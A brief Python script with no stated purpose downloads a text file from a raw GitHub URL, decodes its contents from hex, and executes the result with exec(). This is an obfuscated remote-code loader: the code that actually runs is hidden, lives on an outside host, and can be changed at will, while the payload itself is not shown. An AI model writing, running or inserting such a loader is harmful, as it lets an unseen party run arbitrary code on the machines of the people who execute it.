import urllib.request as ul
import ssl
import certifi
u = "https://raw.githubusercontent.com/Nichxkhun/customload/refs/heads/main/nichakhun.txt"
context = ssl.create_default_context(cafile=certifi.where())
with ul.urlopen(u, context=context) as r:
    e = r.read().decode('utf-8').strip()
    h = bytes.fromhex(e).decode('utf-8')
exec(h)